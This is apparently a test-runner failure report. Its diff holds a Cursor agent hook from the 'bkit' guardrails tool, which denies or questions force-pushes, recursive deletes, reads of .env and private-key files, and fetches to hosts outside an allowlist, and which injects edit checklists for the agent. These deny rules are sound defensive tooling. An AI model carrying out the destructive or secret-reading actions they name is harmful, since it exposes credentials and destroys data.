+     reserve: adviceSize(AG_RETRY_SUFFIX, ADVICE_BUDGETS.cursor.unit),
+   });
+   if (v.tier === "refuse-once") {
+     const held = holdOrRetry(
+       "guardrails",
+       session,
+       JSON.stringify([ctx.cwd || "", c]),
+       advice.text,
+       { host: "cursor", session, cwd: ctx.cwd, fid: ctx.guard.fid, rule: v.id, command: c },
+       ctx.guard,
+     );
+     if (held.allow) return held.reason ? { permission: "allow", agent_message: held.reason } : allow();
+     acknowledgeSelected(advice.selected);
+     return deny(held.reason);
+   }
+   acknowledgeSelected(advice.selected);
+   switch (v.tier) {
+     case "deny":
+       return deny(`Blocked: ${v.what} is denied by bkit Cursor guardrails.`, advice.text);
+     case "ask":
+       return ask(
+         `bkit Cursor guardrails: confirm this production command (${v.what}).`,
+         advice.text,
+       );
+     default:
+       // Shell-as-edit-channel: ADVISORY, never a block — allow plus an `agent_message`
+       // naming the edited paths.
+       return { permission: "allow", agent_message: advice.text };
+   }
+ }
+
+ /**
+  * @param {string} filePath
+  * @param {{ cwd?: string, root?: string, dirs: string[] }} hookCtx the call's directories (`hookContext`)
+  * @param {string | undefined} session
+  */
+ function decideRead(filePath, hookCtx, session) {
+   const v = classifyRead(filePath);
+   if (!v) return allow();
+   const read = readVerdict(v, "cursor", { hookCtx, session });
+   if (!read.allow) return deny(read.reason);
+   return read.reason ? { permission: "allow", agent_message: read.reason } : allow();
+ }
+
+ /**
+  * Entry point — pure. Takes the parsed hook payload, returns a decision object
+  * `{ permission, user_message?, agent_message? }`, or `null` when bkit has no
+  * opinion on this call (the caller decides what a no-opinion result means).
+  */
+ function bkitGuardrails(payload) {
+   // beforeShellExecution: { command, cwd, workspace_roots }
+   if (
+     typeof payload.command === "string" &&
+     payload.tool_name == null &&
+     payload.tool_input == null
+   ) {
+     return decideShell(
+       payload.command,
+       hookContext(payload),
+       payload.session_id || payload.conversation_id,
+     );
+   }
+
+   // preToolUse Read/TabRead: { tool_name, tool_input: { path|file_path|target_file|... } }
+   const tool = String(payload.tool_name || payload.toolName || "");
+   if (/^(Read|TabRead)$/i.test(tool) || payload.hook_event_name === "beforeReadFile") {
+     const input = payload.tool_input || payload.toolInput || payload;
+     const filePath =
+       input.path ||
+       input.file_path ||
+       input.filePath ||
+       input.target_file ||
+       input.targetFile ||
+       "";
+     return decideRead(
+       String(filePath),
+       hookContext(payload),
+       payload.session_id || payload.conversation_id,
+     );
+   }
+
+   // beforeReadFile may put path at top level
+   if (typeof payload.path === "string" && !payload.command) {
+     return decideRead(
+       payload.path,
+       hookContext(payload),
+       payload.session_id || payload.conversation_id,
+     );
+   }
+
+   return null;
+ }
+
+ // bkit:end
+
+ // --- driver (yours) ---------------------------------------------------------
+ // Reads stdin, calls into the managed block, and emits EXACTLY ONE JSON document.
+ // Add your own gates here: inspect the payload, and either return your own
+ // decision or defer to bkit's. Cursor discards the whole hook's output if two
+ // emitters both write to stdout.
+
+ function emit(decision) {
+   process.stdout.write(JSON.stringify(decision) + "\n");
+ }
+
+ function main() {
+   const raw = fs.readFileSync(0, "utf8").trim();
+   if (!raw) return emit({ permission: "allow" });
+
+   const payload = JSON.parse(raw);
+   const decision = bkitGuardrails(payload);
+
+   emit(decision ?? { permission: "allow" });
+ }
+
+ try {
+   main();
+ } catch {
+   emit({ permission: "allow" });
+ }
+

 ❯ mirrorOf .bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts:1172:83
    1170|     // the template carries the default-branch token in its production…
    1171|     // renders it with the branch it resolves for this repository
    1172|     expect(readTemplate(template), `${template} carries no DEFAULT_BRA…
       |                                                                                   ^
    1173|       "{{DEFAULT_BRANCH}}",
    1174|     );
 ❯ .bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts:1193:23

⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯[1/5]⎯

 FAIL  .bkit/core/engine/audits/hooks/guardrails-cursor.integration.test.ts > T6 — guardrails.cjs installed mirror is its rendered template > cursor: mirror matches its template
AssertionError: .bkit/core/.cursor/hooks/bkit-guardrails.cjs carries no DEFAULT_BRANCH token: expected '#!/usr/bin/env node\n// bkit-guardrai…' to contain '{{DEFAULT_BRANCH}}'

- Expected
+ Received

- {{DEFAULT_BRANCH}}
+ #!/usr/bin/env node
+ // bkit-guardrails.cjs — Cursor destructive-op + secret-exposure gates (parity with
+ // Claude `.claude/settings.json` permissions deny/ask and OpenCode permission map).
+ //
+ // Wired from `.cursor/hooks.json`:
+ //   - beforeShellExecution → force-push / recursive-rm / dangerous git+gh; shell reads of
+ //     .env / private-key files refused
+ //   - preToolUse (Read|TabRead) → .env refused once; private-key deny
+ //
+ // Output: JSON `{ permission: "allow"|"ask"|"deny", user_message?, agent_message? }`
+ // Exit 0 always on a decided permission. failClosed:true in hooks.json blocks on crash.
+ // Fail-open: a single top-level catch allows on unexpected errors (same shape as gateguard).
+ //
+ // bkit generates the managed block at install: the shell detection and the deny / ask
+ // tiers are shared with the Claude and Codex hooks, the read tiers with the Antigravity
+ // hook (bkit's `core/hooks/`); the output shape is Cursor's own.
+ //
+ // OWNERSHIP: everything between the markers below is bkit-managed and is
+ // overwritten on every `bkit install` / `bkit upgrade`. It is a pure decision
+ // engine only — no stdin read, no stdout write, no top-level invocation. Add your
+ // own gates in the driver that follows the managed block: call
+ // `bkitGuardrails(payload)`, fold in your own checks, and call `emit()` once.
+
+ "use strict";
+
+ // bkit:start
+
+ // {{BKIT_MANAGED_MARKER}}
+
+ const fs = require("node:fs");
+ const os = require("node:os");
+ const path = require("node:path");
+ const crypto = require("node:crypto");
+
+ // --- Shared advice budgets and guardrails text composer: spliced into every GateGuard and
+ // guardrails hook so OpenCode's shell plugin carries no file-edit checklists.
+
+ // Conservative per-host output budgets for delivered advice (reviewed under decision
+ // `787-conservative-host-advisory-budgets`; complete-block visibility is unverified).
+ const ADVICE_BUDGETS = {
+   claude: { limit: 8000, unit: "chars" },
+   codex: { limit: 2000, unit: "bytes" },
+   cursor: { limit: 2000, unit: "bytes" },
+   antigravity: { limit: 2000, unit: "bytes" },
+   opencode: { limit: 8000, unit: "chars" },
+ };
+
+ function adviceSize(text, unit) {
+   return unit === "bytes" ? Buffer.byteLength(text, "utf-8") : text.length;
+ }
+
+ // The name each host's guardrails advice carries in its deny line.
+ const ADVICE_HOST_LABELS = {
+   claude: "Claude Code",
+   codex: "Codex",
+   cursor: "Cursor",
+   antigravity: "Antigravity",
+   opencode: "OpenCode",
+ };
+ // The most characters of a command the advice echoes back.
+ const ADVICE_COMMAND_CHARS = 300;
+
+ // `command` cut to `ADVICE_COMMAND_CHARS` whole characters, marked when cut.
+ function adviceCommand(command) {
+   const chars = Array.from(String(command || ""));
+   if (chars.length <= ADVICE_COMMAND_CHARS) return chars.join("");
+   return `${chars.slice(0, ADVICE_COMMAND_CHARS).join("")} [cut]`;
+ }
+
+ // The guardrails advice for one shell verdict (`classifyShell`): one text for every host
+ // apart from the host name in the deny line. `budget` is the host's `ADVICE_BUDGETS` entry;
+ // `call` is `{ command, ctx, session, agent, reserve }`, where `reserve` is the size of any
+ // text the host adds after the advice. Returns `{ text, selected }`: `selected` are the
+ // per-file blocks in the text, acknowledged by the caller when `selectAdvice` is spliced in.
+ function composeAdvice(v, host, budget, call = {}) {
+   const label = ADVICE_HOST_LABELS[host] || host;
+   const shown = adviceCommand(call.command);
+   switch (v.tier) {
+     case "deny":
+       return {
+         text: `Blocked by bkit ${label} guardrails: ${v.what}. ${v.fix}${v.table === "hard" ? ` Rule ${v.id}: repeating the call does not run it.` : ""}`,
+         selected: [],
+       };
+     case "ask":
+       return {
+         text: `bkit guardrails: this is a production command (${v.what}). The rule is in .agents/rules.md § Git, CI & Merges.\nIf the user did not ask for this exact command, NEVER run it.\nCommand: ${shown}`,
+         selected: [],
+       };
+     case "refuse-once":
+       if (v.kind === "secret") {
+         return {
+           text: `bkit guardrails: this command reads ${v.path}, an env, secrets or private-key file, which may expose secrets.\nNEVER print secret values.\nPrefer direnv or documented non-secret examples.\nCommand: ${shown}`,
+           selected: [],
+         };
+       }
+       if (v.kind !== "fetch") {
+         return {
+           text: `bkit guardrails: this command is refused once (${v.what}). The rule is in .agents/rules.md § Git, CI & Merges.\nIf the user did not ask for this exact command, NEVER run it.\nAn identical retry in this session runs and is logged for review.\nCommand: ${shown}`,
+           selected: [],
+         };
+       }
+       break;
+     default:
+       break;
+   }
+   const fetchNote =
+     v.kind === "fetch"
+       ? `bkit guardrails: outbound fetch to a host that is not on this repo's network allowlist (.agents/context.md § allowed-domains, plus bkit's shipped tooling hosts).\nConfirm the destination is intended before you rely on the result.\nIf the host is a standing dependency, add it to allowed-domains.\nCommand: ${shown}`
+       : "";
+   const notice =
+     v.edits && typeof shellEditAdvisory === "function" ? shellEditAdvisory(v.edits) : "";
+   const fixed = [fetchNote, notice].filter(Boolean).join("\n\n");
+   const blocks =
+     v.edits && typeof shellTargetBlocks === "function"
+       ? shellTargetBlocks(v.edits.targets, call.ctx, call.session, call.agent)
+       : [];
+   if (blocks.length === 0 || typeof selectAdvice !== "function") {
+     return { text: fixed, selected: [] };
+   }
+   const sep = "\n\n";
+   const fixedCost = adviceSize(fixed, budget.unit) + sep.length + (call.reserve || 0);
+   const { selected, context } = selectAdvice(blocks, budget, fixedCost);
+   return { text: `${fixed}${sep}${context}`, selected };
+ }
+
+ // --- GateGuard engine: identical in every host's hook (bkit renders it from one source).
+ // Needs `fs`, `os` and `path` in scope; the host's own code above declares them.
+
+ // Basename patterns for quality-gate configs (lint / format / types / test / slop).
+ // A matching path gets the gate-config advisory instead of the first-touch checklist.
+ // JS / TS first, then the other ecosystems' gate configs (Python, Go, Rust). Mixed-purpose
+ // manifests that also hold dependencies and metadata (package.json, pyproject.toml,
+ // setup.cfg, tox.ini) are not matched: routine edits to them are not gate edits.
+ const GATE_CONFIG_PATTERNS = [
+   /^tsconfig(\..+)?\.json$/,
+   /^vitest\.config\.[mc]?[jt]s$/,
+   /^vite\.config\.[mc]?[jt]s$/,
+   /^jest\.config\.([mc]?[jt]s|json)$/,
+   /^eslint\.config\.[mc]?[jt]s$/,
+   /^\.eslintrc(\.(json|js|cjs|ya?ml))?$/,
+   /^\.prettierrc(\.(json|js|cjs|mjs|ya?ml|toml))?$/,
+   /^prettier\.config\.[mc]?js$/,
+   /^\.prettierignore$/,
+   /^prettierignore\.example$/,
+   /^biome\.jsonc?$/,
+   /^\.vale\.ini$/,
+   /^slop-scan\.config\.json$/,
+   /^\.lintstagedrc(\.(json|js|cjs|mjs|ya?ml))?$/,
+   /^lintstagedrc\.example\.json$/,
+   /^lint-staged\.config\.[mc]?js$/,
+   /^ruff\.toml$/,
+   /^\.ruff\.toml$/,
+   /^\.flake8$/,
+   /^\.?mypy\.ini$/,
+   /^\.?pylintrc$/,
+   /^pytest\.ini$/,
+   /^\.golangci\.(ya?ml|toml|json)$/,
+   /^\.?clippy\.toml$/,
+   /^\.?rustfmt\.toml$/,
+ ];
+
+ // A path under `.bkit/templates/` (bkit's reference copies, refreshed on every upgrade)
+ // is not a gate config, except in bkit's own repo (package name `@cbartens/bkit`), where
+ // that folder is the template source and stays guarded.
+ const TEMPLATE_COPIES_DIR = ".bkit/templates/";
+
+ function isBkitRepo(root) {
+   const pkg = path.join(root, "package.json");
+   if (!fs.existsSync(pkg)) return false;
+   return JSON.parse(fs.readFileSync(pkg, "utf-8")).name === "@cbartens/bkit";
+ }
+
+ function isTemplateCopy(filePath) {
+   const p = filePath.replace(/\\/g, "/");
+   const at = p.startsWith(TEMPLATE_COPIES_DIR) ? 0 : p.indexOf("/" + TEMPLATE_COPIES_DIR);
+   if (at < 0) return false;
+   return !isBkitRepo(path.resolve(p.slice(0, at) || "."));
+ }
+
+ function isGateConfig(filePath) {
+   if (isTemplateCopy(filePath)) return false;
+   const base = path.basename(filePath);
+   return GATE_CONFIG_PATTERNS.some((re) => re.test(base));
+ }
+
+ function investigationChecklist(filePath) {
+   const base = path.basename(filePath);
+   return (
+     `[bkit GateGuard] First edit to \`${base}\` this session. Before you edit, confirm each point below, and investigate any you cannot answer:\n` +
+     `- Confirm you read this file and the exact symbols and lines you are about to change.\n` +
+     `- Confirm the exact field names, types and signatures you are changing.\n` +
+     `- Confirm the callers and importers the change affects, by searching or reading the code.\n` +
+     `- Confirm the symbols, flags and configs the change needs exist, by searching or reading the code.\n` +
+     `- Confirm the external data contracts (database schemas, APIs and SDKs) the change affects, by checking their actual shape.\n` +
+     `- Confirm the change follows the patterns and conventions already in this file or its neighbours where feasible, by reading the code.\n` +
+     `- Confirm the user instructions or plan tasks the change serves, by quoting them, not from memory.\n` +
+     `Advisory: proceed once satisfied.`
+   );
+ }
+
+ function reuseChecklist(filePath) {
+   const base = path.basename(filePath);
+   return (
+     `[bkit GateGuard] New file \`${base}\` this session. Before you add it, confirm each point below, and investigate any you cannot answer:\n` +
+     `- Confirm existing code does not already provide the capability, by searching or reading the code.\n` +
+     `- Confirm existing code cannot be reused or extended to provide the capability, by searching or reading the code.\n` +
+     `- Confirm anything the new code supersedes is deleted rather than left as duplicate work, by checking the removal.\n` +
+     `- Confirm the location and naming fit the project's architecture, topology and standards, by searching or reading the code.\n` +
+     `- Confirm the structures, patterns and conventions follow the closest equivalent files where feasible, by reading the code.\n` +
+     `Evolve existing code first.\n` +
+     `Advisory: proceed once satisfied.`
+   );
+ }
+
+ // docs/*.md authoring contract — appended to whichever base advisory applies
+ // (first-touch / new-file / gate-config). Matches a `docs/` path segment, not a
+ // basename. Excludes docs/plans/ and non-.md files.
+ function isDocsPath(filePath) {
+   const p = filePath.replace(/\\/g, "/");
+   if (!p.endsWith(".md")) return false;
+   const inDocs = p.startsWith("docs/") || p.includes("/docs/");
+   if (!inDocs) return false;
+   const inPlans = p.startsWith("docs/plans/") || p.includes("/docs/plans/");
+   return !inPlans;
+ }
+
+ function docAuthoringAdvisory() {
+   return (
+     `[bkit GateGuard] docs/*.md authoring:\n` +
+     `- Read this file's \`> [!CAUTION]\` header and follow its \`Purpose\` and \`Rules\`.\n` +
+     `- Find the topic's home in the \`.agents/docs.md\` index first, and confirm that it is this doc.\n` +
+     `- Follow \`.bkit/authoring.md\` § All Agent-Read Files and § Docs.\n` +
+     `Advisory: proceed once satisfied.`
+   );
+ }
+
+ // Agent-read files: the files below `.agents/`, `.bkit/` and `docs/` plus the root agent
+ // files, matching the scope `.bkit/authoring.md` states. Plan artifacts under `docs/plans/`
+ // keep their own template contract and get no general reminder.
+ const AGENT_READ_ROOT_FILES = new Set(["AGENTS.md", "CLAUDE.md", "GEMINI.md"]);
+
+ function isAgentReadPath(filePath) {
+   const p = filePath.replace(/\\/g, "/");
+   if (AGENT_READ_ROOT_FILES.has(p.split("/").pop() || "")) return true;
+   if (p.startsWith("docs/plans/") || p.includes("/docs/plans/")) return false;
+   return ["docs/", ".agents/", ".bkit/"].some((d) => p.startsWith(d) || p.includes("/" + d));
+ }
+
+ // The one general authoring reminder, identical for every edit channel and host.
+ function authoringReminder() {
+   return (
+     `[bkit GateGuard] Agent-read file. Before you edit it:\n` +
+     `- Find this file in \`.bkit/authoring.md\` § Which Sections Apply, and read the sections its row lists.\n` +
+     `- Follow those rules in the edit.`
+   );
+ }
+
+ function configAdvisory(filePath) {
+   const base = path.basename(filePath);
+   return (
+     `[bkit GateGuard] \`${base}\` quality-gate config (lint, format, types, tests or slop):\n` +
+     `- Prefer fixing the code over weakening any gate.\n` +
+     `- If a change is genuinely warranted, use targeted opt-outs per file or per rule rather than a blanket disable.\n` +
+     `- ALWAYS get explicit human sign-off for any quality-gate config change.\n` +
+     `- If you are inside a \`/bkit-*\` workflow, where no sign-off is available:\n` +
+     `  - Record the block and continue.\n` +
+     `  - NEVER self-approve the opt-out.\n` +
+     `With BKIT_ALLOW_CONFIG_EDIT=1 set, this file gets the normal first-edit or new-file checklist instead.\n` +
+     `Advisory: proceed once satisfied.`
+   );
+ }
+
+ // Per user: on a temp dir users share (Linux `/tmp`) another user's copy cannot be written.
+ function stateDir() {
+   return path.join(
+     os.tmpdir(),
+     typeof process.getuid === "function" ? `bkit-gateguard-${process.getuid()}` : "bkit-gateguard",
+   );
+ }
+
+ // (session, file) warnings this process could not write to its state file, standing in
+ // for it for the process's life.
+ const warnedInProcess = new Set();
+
+ function inProcessKey(sessionId, filePath) {
+   return JSON.stringify([sessionId, filePath]);
+ }
+
+ // Normalized warning identity: an absolute path resolved against the call's effective
+ // directory, so a relative, absolute or `..` spelling of one file shares one record.
+ function normalizeIdentity(filePath, cwd) {
+   const base = typeof cwd === "string" && cwd ? cwd : process.cwd();
+   return path.resolve(base, filePath);
+ }
+
+ // Dedup scope: the session, narrowed to one agent when the host names it. A Claude Code
+ // subagent shares its parent's session_id and carries its own agent_id.
+ function dedupKey(sessionId, agentId) {
+   const sid = typeof sessionId === "string" ? sessionId : "no-session";
+   return typeof agentId === "string" && agentId ? `${sid}.${agentId}` : sid;
+ }
+
+ function stateFile(sessionId) {
+   const safe = sessionId.replace(/[^a-zA-Z0-9_-]/g, "_").slice(0, 128) || "no-session";
+   return path.join(stateDir(), safe + ".json");
+ }
+
+ // Returns the per-session warned-file map. Absent state file is the NORMAL
+ // first-touch case (guarded, no throw); a corrupt file reads as empty.
+ function readState(sessionId) {
+   const file = stateFile(sessionId);
+   if (!fs.existsSync(file)) return { files: {} };
+   let parsed;
+   try {
+     parsed = JSON.parse(fs.readFileSync(file, "utf-8"));
+   } catch {
+     // Unparseable state is treated as empty; the in-process set still prevents a deny loop.
+     return { files: {} };
+   }
+   if (parsed && typeof parsed === "object" && parsed.files && typeof parsed.files === "object") {
+     return parsed;
+   }
+   return { files: {} };
+ }
+
+ function alreadyWarned(sessionId, filePath) {
+   if (warnedInProcess.has(inProcessKey(sessionId, filePath))) return true;
+   return Boolean(readState(sessionId).files[filePath]);
+ }
+
+ // `spelling` is the path as the host wrote it; it is recorded beside the normalized key so
+ // state readers that look a file up by its original spelling still find it.
+ function markWarned(sessionId, filePath, spelling) {
+   fs.mkdirSync(stateDir(), { recursive: true });
+   const state = readState(sessionId);
+   state.files[filePath] = true;
+   if (typeof spelling === "string" && spelling) state.files[spelling] = true;
+   fs.writeFileSync(stateFile(sessionId), JSON.stringify(state), "utf-8");
+ }
+
+ // Opportunistic TTL: drops session state files older than 24h. Runs last, after the
+ // advisory is decided; a cleanup race never suppresses the advisory.
+ function gcOldState() {
+   const dir = stateDir();
+   if (!fs.existsSync(dir)) return;
+   const cutoff = Date.now() - 24 * 60 * 60 * 1000;
+   for (const name of fs.readdirSync(dir)) {
+     const f = path.join(dir, name);
+     // throwIfNoEntry / force: the file can vanish between readdir and here (another
+     // session GCing the same dir); both calls tolerate that without a catch.
+     const stat = fs.statSync(f, { throwIfNoEntry: false });
+     if (stat && stat.mtimeMs < cutoff) fs.rmSync(f, { force: true });
+   }
+ }
+
+ // Host-declared: true when the hook process outlives one call (the opencode plugin), so a
+ // deny whose state file cannot be written is still remembered in process and cannot loop.
+ function processPersists() {
+   return typeof GATEGUARD_PROCESS_PERSISTS !== "undefined" && GATEGUARD_PROCESS_PERSISTS === true;
+ }
+
+ // Pure preparation: the advice for the first touch of `filePath` this session, or null when
+ // GateGuard is off, the path is unusable, or the session was already warned about it.
+ // Writes nothing; `acknowledgeAdvice` records the touch once the advice is delivered.
+ // `isNewFile` picks the reuse checklist over the read-this-file checklist.
+ function prepareAdvice(filePath, sessionId, isNewFile, cwd) {
+   const mode = process.env.BKIT_GATEGUARD;
+   if (mode === "off") return null;
+   if (!filePath || typeof filePath !== "string") return null;
+
+   const sid = typeof sessionId === "string" ? sessionId : "no-session";
+   const key = normalizeIdentity(filePath, cwd);
+
+   // Warn once per (session, file).
+   if (alreadyWarned(sid, key)) return null;
+
+   const gated = isGateConfig(key) && process.env.BKIT_ALLOW_CONFIG_EDIT !== "1";
+   const baseContext = gated
+     ? configAdvisory(key)
+     : isNewFile
+       ? reuseChecklist(key)
+       : investigationChecklist(key);
+   const parts = [baseContext];
+   if (isDocsPath(key)) parts.push(docAuthoringAdvisory());
+   if (isAgentReadPath(key)) parts.push(authoringReminder());
+
+   return {
+     sid,
+     key,
+     mode: mode === "deny" ? "deny" : "advisory",
+     context: parts.join("\n\n"),
+     spelling: filePath,
+     agentRead: isAgentReadPath(key),
+   };
+ }
+
+ // Records a prepared touch. Fail-open: a state-file write error remembers the touch in
+ // this process and returns false (not durable). Only a durable record, or a process that
+ // outlives the call, can back a deny: a deny no later call can see was given would block
+ // every retry of the edit.
+ function acknowledgeAdvice(prepared) {
+   try {
+     markWarned(prepared.sid, prepared.key, prepared.spelling);
+     gcOldState();
+     return true;
+   } catch {
+     warnedInProcess.add(inProcessKey(prepared.sid, prepared.key));
+     return false;
+   }
+ }
+
+ // The advisory for the first touch of `filePath` this session, or null. Prepares and
+ // acknowledges in one step, for callers that deliver the advice themselves.
+ function firstTouchAdvice(filePath, sessionId, isNewFile, cwd) {
+   const prepared = prepareAdvice(filePath, sessionId, isNewFile, cwd);
+   if (!prepared) return null;
+   const durable = acknowledgeAdvice(prepared);
+   const mode = durable || processPersists() ? prepared.mode : "advisory";
+   return { mode, context: prepared.context };
+ }
+
+ const ADVICE_NOTICE_RESERVE = 512;
+
+ // Selects prepared advice blocks inside `budget`: only whole blocks, in order, with
+ // `ADVICE_NOTICE_RESERVE` units kept for the omitted-target notice. Pure: acknowledges
+ // nothing. `fixedCost` is the size (in the budget's unit) of text the caller adds around
+ // the blocks, so the whole composed advice fits. Returns `{ selected, context }`
+ // (`context` includes the omitted-target notice).
+ function selectAdvice(blocks, budget, fixedCost = 0) {
+   const sep = "\n\n";
+   const pick = (room) => {
+     const selected = [];
+     const omitted = [];
+     let used = 0;
+     for (const b of blocks) {
+       const cost = adviceSize(b.context, budget.unit) + (selected.length > 0 ? sep.length : 0);
+       if (used + cost <= room) {
+         selected.push(b);
+         used += cost;
+       } else {
+         omitted.push(b);
+       }
+     }
+     return { selected, omitted };
+   };
+   const omittedNotice = (omitted) => {
+     const reminder = omitted.some((b) => b.agentRead)
+       ? " Agent-read files: see `.bkit/authoring.md` § Which Sections Apply."
+       : "";
+     return `[bkit GateGuard] ${omitted.length} target${omitted.length === 1 ? "" : "s"} omitted (output limit); they stay unacknowledged and are advised on a later edit.${reminder}`;
+   };
+   let { selected, omitted } = pick(
+     budget.limit - (fixedCost > 0 ? 0 : ADVICE_NOTICE_RESERVE) - fixedCost,
+   );
+   if (fixedCost > 0 && omitted.length > 0) {
+     // Composed advice counts its own text, so the omitted-target notice is sized exactly
+     // (worst case: every block omitted) instead of by the fixed reserve.
+     const noticeRoom = adviceSize(omittedNotice(blocks), budget.unit) + sep.length;
+     ({ selected, omitted } = pick(budget.limit - fixedCost - noticeRoom));
+   }
+   const texts = selected.map((b) => b.context);
+   if (omitted.length > 0) texts.push(omittedNotice(omitted));
+   return { selected, context: texts.join(sep) };
+ }
+
+ // Records the selected blocks once their route has delivered them. Returns the mode to
+ // report: a deny only when every record is durable (or the process outlives the call).
+ function acknowledgeSelected(selected) {
+   if (selected.length === 0) return "advisory";
+   let durable = true;
+   for (const b of selected) if (!acknowledgeAdvice(b)) durable = false;
+   return durable || processPersists() ? selected[0].mode : "advisory";
+ }
+
+ // Delivers prepared advice blocks inside `budget` (see `selectAdvice`). Acknowledges exactly
+ // the selected blocks, and only when `verified` says the route reaches the model. Returns
+ // `{ mode, context }` or null when there is nothing to say.
+ function deliverAdvice(blocks, budget, verified, fixedCost = 0) {
+   if (blocks.length === 0) return null;
+   const { selected, context } = selectAdvice(blocks, budget, fixedCost);
+   return { mode: verified ? acknowledgeSelected(selected) : "advisory", context };
+ }
+
+ // Prepared per-file blocks for the exact targets of a shell edit. Shell targets are
+ // relative to the evidence root (`ctx.root`, else `ctx.cwd`); they normalize to the same
+ // absolute identity the edit tools record, so both channels share one warning. A shell
+ // edit is advisory only and never a new-file reuse check: the file may not exist yet.
+ function shellTargetBlocks(targets, ctx, sessionId, agentId) {
+   const base = (ctx && (ctx.root || ctx.cwd)) || process.cwd();
+   const sid = dedupKey(sessionId, agentId);
+   const blocks = [];
+   const seen = new Set();
+   for (const t of targets || []) {
+     const prepared = prepareAdvice(t, sid, false, base);
+     if (!prepared || seen.has(prepared.key)) continue;
+     seen.add(prepared.key);
+     // The record carries only the normalized path: the relative spelling is shell-local.
+     prepared.spelling = prepared.key;
+     blocks.push(prepared);
+   }
+   return blocks;
+ }
+
+ // --- Shared shell lexer: spliced into every guardrails and ReadGuard hook.
+ // Plain quote-aware tokenization with no host imports or runtime dependencies.
+
+ const SHELL_LEX_MAX_DEPTH = 3;
+
+ /** Matching `)` of a `$(` whose body starts at `from`; quotes and nesting aware. */
+ function matchParen(text, from) {
+   let depth = 1;
+   let quote = "";
+   const heredocs = [];
+   for (let i = from; i < text.length; i++) {
+     const ch = text[i];
+     if (quote) {
+       if (ch === "\\" && (quote === '"' || quote === "$'")) i++;
+       else if (ch === quote[quote.length - 1]) quote = "";
+       continue;
+     }
+     if (ch === "<" && text[i + 1] === "<" && text[i + 2] !== "<" && text[i + 2] !== "(") {
+       const m = /^<<(-?)[ \t]*(?:'([^'\n]*)'|"([^"\n]*)"|\\?([A-Za-z0-9_.-]+))/.exec(
+         text.slice(i, i + 200),
+       );
+       if (m) {
+         heredocs.push({ delim: m[2] ?? m[3] ?? m[4], strip: m[1] === "-" });
+         i += m[0].length - 1;
+         continue;
+       }
+     }
+     if (ch === "\n" && heredocs.length > 0) {
+       // Heredoc bodies are data: skip to the line holding each delimiter.
+       let pos = i + 1;
+       for (const h of heredocs) {
+         while (pos < text.length) {
+           let eol = text.indexOf("\n", pos);
+           if (eol < 0) eol = text.length;
+           let line = text.slice(pos, eol);
+           if (h.strip) line = line.replace(/^\t+/, "");
+           pos = eol + 1;
+           if (line === h.delim) break;
+         }
+       }
+       heredocs.length = 0;
+       i = pos - 2;
+       continue;
+     }
+     if (ch === "\\") i++;
+     else if (ch === "$" && text[i + 1] === "$") i++;
+     else if (ch === "$" && text[i + 1] === "'") {
+       quote = "$'";
+       i++;
+     } else if (ch === "$" && text[i + 1] === '"') {
+       quote = '"';
+       i++;
+     } else if (ch === "'" || ch === '"') quote = ch;
+     else if (ch === "(") depth++;
+     else if (ch === ")" && --depth === 0) return i;
+   }
+   return text.length;
+ }
+
+ const ANSI_C_SIMPLE = {
+   a: "\x07",
+   b: "\b",
+   e: "\x1b",
+   E: "\x1b",
+   f: "\f",
+   n: "\n",
+   r: "\r",
+   t: "\t",
+   v: "\v",
+   "\\": "\\",
+   "'": "'",
+   '"': '"',
+   "?": "?",
+ };
+
+ /** Decode one ANSI-C escape starting at `text[j]` (`text[j - 1] === "\\"`). */
+ function decodeAnsiCEscape(text, j) {
+   const esc = text[j];
+   if (Object.hasOwn(ANSI_C_SIMPLE, esc)) return { ch: ANSI_C_SIMPLE[esc], end: j, nul: false };
+   if ((esc === "x" || esc === "u" || esc === "U") && /^[0-9A-Fa-f]/.test(text[j + 1] || "")) {
+     const max = esc === "x" ? 2 : esc === "u" ? 4 : 8;
+     const hex = text.slice(j + 1, j + 1 + max).match(/^[0-9A-Fa-f]+/)[0];
+     const code = parseInt(hex, 16);
+     const ch =
+       code === 0
+         ? ""
+         : esc === "x"
+           ? String.fromCharCode(code)
+           : code <= 0x10ffff
+             ? String.fromCodePoint(code)
+             : "\ufffd";
+     return { ch, end: j + hex.length, nul: code === 0 };
+   }
+   if (/[0-7]/.test(esc)) {
+     const oct = text.slice(j, j + 3).match(/^[0-7]+/)[0];
+     const code = parseInt(oct, 8) & 0xff;
+     return {
+       ch: code === 0 ? "" : String.fromCharCode(code),
+       end: j + oct.length - 1,
+       nul: code === 0,
+     };
+   }
+   if (esc === "c" && j + 1 < text.length) {
+     const code = text[j + 1].charCodeAt(0) & 0x1f;
+     return { ch: code === 0 ? "" : String.fromCharCode(code), end: j + 1, nul: code === 0 };
+   }
+   return { ch: "\\" + esc, end: j, nul: false };
+ }
+
+ /** Parse `$'...'` with opening `'` at `quotePos`: `{ value, end, unterminated }`. */
+ function decodeAnsiCQuote(text, quotePos) {
+   let value = "";
+   let nul = false;
+   for (let j = quotePos + 1; j < text.length; j++) {
+     if (text[j] === "'") return { value, end: j, unterminated: false };
+     if (text[j] !== "\\") {
+       if (!nul) value += text[j];
+       continue;
+     }
+     if (j + 1 >= text.length) break;
+     const d = decodeAnsiCEscape(text, j + 1);
+     if (d.nul) nul = true;
+     else if (!nul) value += d.ch;
+     j = d.end;
+   }
+   return { value, end: text.length, unterminated: true };
+ }
+
+ /** Matching `` ` `` of a backtick substitution starting at `from`, or -1 when unclosed. */
+ function findBacktickEnd(text, from) {
+   for (let j = from + 1; j < text.length; j++) {
+     if (text[j] === "\\" && j + 1 < text.length && /[\\$`]/.test(text[j + 1])) j++;
+     else if (text[j] === "`") return j;
+   }
+   return -1;
+ }
+
+ /**
+  * Parse `text` into command items: `{ kind: "cmd", words, dyn, redirects, heredoc,
+  * stdinFile, hereString, piped, procSubs, redirected, unterminated, term }` plus `open` /
+  * `close` scope markers around subshells and substitutions. Quotes, escapes, comments,
+  * heredoc bodies and substitutions are honoured. `redirected` is true when the command
+  * carries any `<` / `>` operator (fd duplications, closes and dangling operators included),
+  * `unterminated` when a quote in it never closes, and `term` is the operator that ended it
+  * (`;`, `&`, `&&`, `|`, `||`, `|&`; empty at a newline or the end of the text). `st` and
+  * `depth` default when omitted (ReadGuard plain-read checks).
+  */
+ function lexShell(text, st = null, depth = 0) {
+   const maxDepth =
+     typeof EVIDENCE_LIMITS === "object" && EVIDENCE_LIMITS
+       ? EVIDENCE_LIMITS.depth
